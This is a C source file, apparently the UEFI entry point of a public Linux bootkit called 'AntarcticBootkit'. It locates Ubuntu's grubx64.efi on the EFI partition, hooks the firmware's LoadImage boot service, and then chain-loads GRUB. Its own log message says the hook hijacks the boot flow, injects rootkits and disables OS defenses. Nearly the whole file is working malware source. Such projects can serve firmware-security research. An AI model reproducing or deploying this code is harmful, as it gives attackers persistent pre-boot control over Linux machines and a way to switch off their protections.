// --------------------------------------------------------------------------------------------------------------------------------------------
// --------------------------------------------------------------------------------------------------------------------------------------------



// START -> LIBRARIES -------------------------------------------------------------------------------------------------------------------------
// START -> LIBRARIES -------------------------------------------------------------------------------------------------------------------------




// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Uefi.h
// Root include file for Mde Package UEFI, UEFI_APPLICATION type modules. This is the include file for any module of type UEFI and UEFI_APPLICATION. Uefi modules only use types defined via this include file and can be ported easily to any environment.
#include <Uefi.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/UefiApplicationEntryPoint.h
// Module entry point library for UEFI Applications.
#include <Library/UefiApplicationEntryPoint.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/UefiBootServicesTableLib.h
// Provides a service to retrieve a pointer to the EFI Boot Services Table. Only available to DXE and UEFI module types.
#include <Library/UefiBootServicesTableLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/UefiLib.h
// Provides library functions for common UEFI operations. Only available to DXE and UEFI module types. The UEFI Library provides functions and macros that simplify the development of UEFI Drivers and UEFI Applications. These functions and macros help manage EFI events, build simple locks utilizing EFI Task Priority Levels (TPLs), install EFI Driver Model related protocols, manage Unicode string tables for UEFI Drivers, and print messages on the console output and standard error devices.
#include <Library/UefiLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/SynchronizationLib.h
// Provides synchronization functions.
#include <Library/SynchronizationLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/DevicePathLib.h
// Provides library functions to construct and parse UEFI Device Paths. This library provides defines, macros, and functions to help create and parse EFI_DEVICE_PATH_PROTOCOL structures.
#include <Library/DevicePathLib.h>



// START -> PROTOCOLS -------------------------------------------------------------------------------------------------------------------------
// START -> PROTOCOLS -------------------------------------------------------------------------------------------------------------------------



// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Protocol/LoadedImage.h
// UEFI 2.0 Loaded image protocol definition. Every EFI driver and application is passed an image handle when it is loaded. This image handle will contain a Loaded Image Protocol.
#include <Protocol/LoadedImage.h>



// START -> LOCAL -----------------------------------------------------------------------------------------------------------------------------
// START -> LOCAL -----------------------------------------------------------------------------------------------------------------------------



#include <Modules/Module0_PreBoot/Functions/Functions00Setup.h>
#include <Modules/Module0_PreBoot/Functions/Utils/Utils03Debug.h>
#include <Modules/Module1_Boot/Utils/Utils06Hooks.h>
#include <Modules/Module1_Boot/Hooks/Hooks02LoadImage.h>



// START -> STRUCTURES ------------------------------------------------------------------------------------------------------------------------
// START -> STRUCTURES ------------------------------------------------------------------------------------------------------------------------



#include <Modules/Module1_Boot/Structures/Structures01PortableExecutable.h>



// START -> GLOBAL VARIABLES ------------------------------------------------------------------------------------------------------------------
// START -> GLOBAL VARIABLES ------------------------------------------------------------------------------------------------------------------



// Global Path to boot Linux
STATIC CONST CHAR16 *Global_BootTargetPath  = L"\\EFI\\ubuntu\\grubx64.efi";



// START -> FUNCTIONS -------------------------------------------------------------------------------------------------------------------------
// START -> FUNCTIONS -------------------------------------------------------------------------------------------------------------------------



/**
	@brief          The entry point for the UEFI Application.
	@details        This function is invoked by the UEFI firmware when the application is loaded.


	@param[in]      ImageHandle         The firmware allocated handle for the EFI image.
	@param[in]      SystemTable         A pointer to the EFI System Table.


	@retval         EFI_SUCCESS         The entry point is executed successfully.
	@retval         other               Some error occurs when executing this entry point.
**/
EFI_STATUS
UefiMain (
	IN              EFI_HANDLE          ImageHandle,
	IN              EFI_SYSTEM_TABLE    *SystemTable
)
{
	// ---------------------------------------------------------------------------------------------------------------------
	// Hello


	// ---------------------------------------------------------------------------------------------------------------------
	// Variables
	EFI_STATUS Status;


	// ---------------------------------------------------------------------------------------------------------------------
	// Setup
	Status = PreBoot_FunctionsSetup_Configure();

	// Failed
	if (EFI_ERROR(Status))
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit [UEFIApplication.c] (UefiMain) - PreBoot_FunctionsSetup_Configure failed: %r (%llx).\r\n", Status, Status);
		return Status;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Hello
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit [UEFIApplication.c] (UefiMain) - Hello world from the first public Linux UEFI bootkit, by TheMalwareGuardian\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Launch
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit [UEFIApplication.c] (UefiMain) - Attempting to launch Boot Target %s\r\n", Global_BootTargetPath);


	// ---------------------------------------------------------------------------------------------------------------------
	// Variables
	EFI_LOADED_IMAGE_PROTOCOL *LoadedImage;
	EFI_SIMPLE_FILE_SYSTEM_PROTOCOL *SimpleFileSystem;
	EFI_FILE_HANDLE Root;
	EFI_FILE_HANDLE File;
	EFI_DEVICE_PATH_PROTOCOL *FilePathDevicePath;
	EFI_HANDLE FileImageHandle;


	// ---------------------------------------------------------------------------------------------------------------------
	// Get the LoadedImage protocol for the current image
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit [UEFIApplication.c] (UefiMain) - Get the LoadedImage protocol for the current image\r\n");

	// Queries a handle to determine if it supports a specified protocol.
	// https://uefi.org/specs/UEFI/2.11/07_Services_Boot_Services.html#efi-boot-services-handleprotocol
	// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Protocol/LoadedImage.h#L79
	Status = gBS->HandleProtocol(ImageHandle, &gEfiLoadedImageProtocolGuid, (VOID**)&LoadedImage);

	// Failed
	if (EFI_ERROR(Status))
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit [UEFIApplication.c] (UefiMain) - gBS->HandleProtocol [gEfiLoadedImageProtocolGuid] failed: %r (%llx).\r\n", Status, Status);
		return Status;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Get the Simple File System Protocol of the device we're on
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit [UEFIApplication.c] (UefiMain) - Get the Simple File System Protocol of the device we're on\r\n");

	// Queries a handle to determine if it supports a specified protocol.
	// https://uefi.org/specs/UEFI/2.11/07_Services_Boot_Services.html#efi-boot-services-handleprotocol
	// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Protocol/SimpleFileSystem.h#L551
	Status = gBS->HandleProtocol(LoadedImage->DeviceHandle, &gEfiSimpleFileSystemProtocolGuid, (VOID**)&SimpleFileSystem);

	// Failed
	if (EFI_ERROR(Status))
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit [UEFIApplication.c] (UefiMain) - gBS->HandleProtocol [gEfiSimpleFileSystemProtocolGuid] failed: %r (%llx).\r\n", Status, Status);
		return EFI_ABORTED;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Open the volume to get the root directory of the ESP
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit [UEFIApplication.c] (UefiMain) - Open the volume to get the root directory of the ESP\r\n");

	// Opens the root directory on a volume.
	// https://uefi.org/specs/UEFI/2.11/13_Protocols_Media_Access.html?highlight=openvolume#efi-simple-file-system-protocol-openvolume
	Status = SimpleFileSystem->OpenVolume(SimpleFileSystem, &Root);

	// Failed
	if (EFI_ERROR(Status))
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit [UEFIApplication.c] (UefiMain) - SimpleFileSystem->OpenVolume failed: %r (%llx).\r\n", Status, Status);
		return Status;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Attempt to open the file in read mode
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit [UEFIApplication.c] (UefiMain) - Attempt to open the file in read mode\r\n");

	// Opens a new file relative to the source file’s location.
	// https://uefi.org/specs/UEFI/2.11/13_Protocols_Media_Access.html#efi-file-protocol-open
	Status = Root->Open(Root, &File, (CHAR16 *)Global_BootTargetPath , EFI_FILE_MODE_READ, 0);

	// Failed
	if (EFI_ERROR(Status))
	{
		// Closes a specified file handle.
		// https://uefi.org/specs/UEFI/2.11/13_Protocols_Media_Access.html#efi-file-protocol-close
		Root->Close(Root);

		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit [UEFIApplication.c] (UefiMain) - Root->Open failed: %r (%llx).\r\n", Status, Status);
		return Status;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Convert file path to device path
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit [UEFIApplication.c] (UefiMain) - Convert file path to device path\r\n");

	// Allocates a device path for a file and appends it to an existing device path.
	// https://github.com/tianocore/edk2/blob/master/MdePkg/Library/UefiDevicePathLibDevicePathProtocol/UefiDevicePathLib.c#L688
	FilePathDevicePath = FileDevicePath(LoadedImage->DeviceHandle, (CHAR16 *)Global_BootTargetPath );

	// Failed
	if (FilePathDevicePath == NULL)
	{
		// Closes a specified file handle.
		// https://uefi.org/specs/UEFI/2.11/13_Protocols_Media_Access.html#efi-file-protocol-close
		File->Close(File);
		Root->Close(Root);

		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit [UEFIApplication.c] (UefiMain) - FileDevicePath failed.\r\n");
		return EFI_OUT_OF_RESOURCES;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Hook gBS->LoadImage
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit [UEFIApplication.c] (UefiMain) - Hooking gBS->LoadImage as the initial step to hijack the boot flow, inject rootkits, and disable OS defenses\r\n");

	Global_UtilsHooks_OriginalFunction_Uefi_BootServicesLoadImage = (EFI_IMAGE_LOAD)Boot_HooksLoadImage_HookServiceTablePointer(&gBS->Hdr, (VOID**)&gBS->LoadImage, (VOID*)&Boot_HooksLoadImage_HookgBSLoadImage);


	// ---------------------------------------------------------------------------------------------------------------------
	// Load the image
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit [UEFIApplication.c] (UefiMain) - Load the image\r\n");

	// Loads an EFI image into memory.
	// https://uefi.org/specs/UEFI/2.11/07_Services_Boot_Services.html#efi-boot-services-loadimage
	Status = gBS->LoadImage(FALSE, gImageHandle, FilePathDevicePath, NULL, 0, &FileImageHandle);

	// Failed
	if (EFI_ERROR(Status))
	{
		// Closes a specified file handle.
		// https://uefi.org/specs/UEFI/2.11/13_Protocols_Media_Access.html#efi-file-protocol-close
		File->Close(File);
		Root->Close(Root);

		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit [UEFIApplication.c] (UefiMain) - gBS->LoadImage failed: %r (%llx).\r\n", Status, Status);
		return Status;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Start the image
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit [UEFIApplication.c] (UefiMain) - Start the image\r\n");

	// Transfers control to a loaded image’s entry point.
	// https://uefi.org/specs/UEFI/2.11/07_Services_Boot_Services.html#efi-boot-services-startimage
	Status = gBS->StartImage(FileImageHandle, NULL, NULL);

	// Failed
	if (EFI_ERROR(Status))
	{
		// Closes a specified file handle.
		// https://uefi.org/specs/UEFI/2.11/13_Protocols_Media_Access.html#efi-file-protocol-close
		File->Close(File);
		Root->Close(Root);

		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit [UEFIApplication.c] (UefiMain) - gBS->StartImage failed: %r (%llx).\r\n", Status, Status);
		return Status;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Bye
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit [UEFIApplication.c] (UefiMain) - Bye\r\n");

	// Closes a specified file handle.
	// https://uefi.org/specs/UEFI/2.11/13_Protocols_Media_Access.html#efi-file-protocol-close
	File->Close(File);
	Root->Close(Root);


	// ---------------------------------------------------------------------------------------------------------------------
	// Return
	return EFI_SUCCESS;
}



// --------------------------------------------------------------------------------------------------------------------------------------------
// --------------------------------------------------------------------------------------------------------------------------------------------
